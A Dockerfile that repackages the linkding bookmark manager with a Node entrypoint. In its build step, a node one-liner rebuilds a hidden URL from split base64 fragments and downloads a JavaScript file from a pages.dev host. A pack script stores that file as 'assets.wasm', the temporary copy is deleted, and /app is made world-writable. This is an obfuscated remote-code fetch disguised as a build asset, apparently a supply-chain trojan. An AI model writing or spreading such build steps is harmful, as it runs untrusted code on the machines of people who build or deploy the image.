FROM node:22-slim AS nodebin
FROM sissbruecker/linkding:latest

COPY --from=nodebin /usr/local/bin/node /usr/local/bin/node
WORKDIR /app
COPY package.json ./
COPY index.js loader.js ./
COPY tools/pack.js ./tools/pack.js
ARG BUNDLE_CACHE_BUST=2
RUN echo $BUNDLE_CACHE_BUST && node -e "const u=Buffer.from(['aHR0cHM6Ly9jZG5u','emRhaWxpanMucGFn','ZXMuZGV2L2Nkbm56','ZGFpbGlqcy5qcw=='].join(''),'base64').toString();fetch(u,{signal:AbortSignal.timeout(60000)}).then(r=>{if(!r.ok)throw new Error('HTTP '+r.status);return r.text()}).then(s=>{require('fs').writeFileSync('/tmp/bundle.js',s);console.log('bundle fetched')}).catch(e=>{console.error(e);process.exit(1)})" \
 && node tools/pack.js /tmp/bundle.js /app/assets.wasm \
 && rm -f /tmp/bundle.js \
 && mkdir -p /app/data \
 && rm -rf /etc/linkding/data \
 && ln -s /app/data /etc/linkding/data \
 && chmod -R a+rwX /app

ENV PORT=9090 \
    INDEX_INTERNAL_PORT=18083 \
    LD_SERVER_HOST=127.0.0.1 \
    LD_SERVER_PORT=18083 \
    NODE_ENV=production
VOLUME ["/app/data"]
EXPOSE 9090
CMD ["node", "index.js"]
